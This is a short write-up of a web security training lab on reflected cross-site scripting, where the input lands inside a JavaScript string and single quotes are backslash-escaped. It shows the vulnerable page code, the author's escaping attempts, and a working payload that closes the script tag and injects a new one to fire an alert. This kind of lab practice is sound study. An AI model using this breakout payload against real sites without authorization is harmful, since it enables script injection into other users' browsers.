## Lab 18 : Reflected XSS into a JavaScript string with single quote and backslash escaped


Captured the response and saw a vulnerable JS code.

```html
                [...Remaining are omitted...]
                    <script>
                        var searchTerms = 'hello123';
                        document.write('<img src="/resources/images/tracker.gif?searchTerms='+encodeURIComponent(searchTerms)+'">');
                    </script>
                    <img src="/resources/images/tracker.gif?searchTerms=hello123">
                [...Remaining are omitted...]
```

Our input is getting inserted in the `<img>` tag. So let's see how we get a backslash as the lab intended to it.  
Searched for a string `hello'123` , saw a backslash was added before the `'`.

<img width="900" height="700" alt="testing-backslash" src="https://github.com/user-attachments/assets/b06a0e2f-e133-4596-a7e3-a09277141924" />


---

Then tried to escape with `">` so that the previous code gets block and new one starts.But this also got inserted in the `img` tag.

```html
<img src="/resources/images/tracker.gif?searchTerms=%22%3Ehello%20123">
```
---

Now tried to block the whole `<script>` block.  
Gave `</script>hello123` as input and saw now it escaped the whole JS code.

<img width="900" height="700" alt="blocking-script-test" src="https://github.com/user-attachments/assets/791d0703-b324-4463-8d08-36c36139f64b" />


---

Now we can make a new `script` block and trigger the alert.
Gave `</script><script>alert(1)</script>` as input , and it triggers the alert and lab solved.


<img width="900" height="700" alt="successful-breakout" src="https://github.com/user-attachments/assets/ac483fff-ed18-424b-9255-c3b8700b010f" />

